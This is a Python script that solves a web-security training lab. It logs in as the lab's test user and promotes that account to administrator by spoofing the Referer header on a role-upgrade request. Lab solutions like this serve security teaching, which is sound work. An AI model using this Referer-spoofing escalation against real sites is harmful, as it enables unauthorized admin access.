import requests
from urllib.parse import urljoin

base_url = input("Enter lab URL: ")
# base_url = "https://0a3800e203ddbf9d81fd759f00530028.web-security-academy.net"

session = requests.Session()

login_url = urljoin(base_url, '/login')

login_data = {
    "username": "wiener",
    "password": "peter"
}
print("=" * 60)

print("Logging in as wiener")
response = session.post(login_url, data=login_data)
print(f"Status Code: {response.status_code}")

print("=" * 60)

print("Upgrading wiener user to administrator")
admin_upgrade_url = urljoin(base_url, '/admin-roles?username=wiener&action=upgrade')

# Spoofing Referer Header by adding /admin
response = session.get(admin_upgrade_url, headers={"Referer": urljoin(base_url, '/admin')})

print(f"Status Code: {response.status_code}")

print("=" * 60)

if "wiener (ADMIN)" in response.text:
    print("[+] User promoted successfully")
else:
    print("[-] User promotion failed")

response = session.get(base_url)
# print(response.text)
print("=" * 60)
if "Congratulations" in response.text:
    print("[+] Lab Solved!")
else:
    print("[!] Lab Not Solved")
print("=" * 60)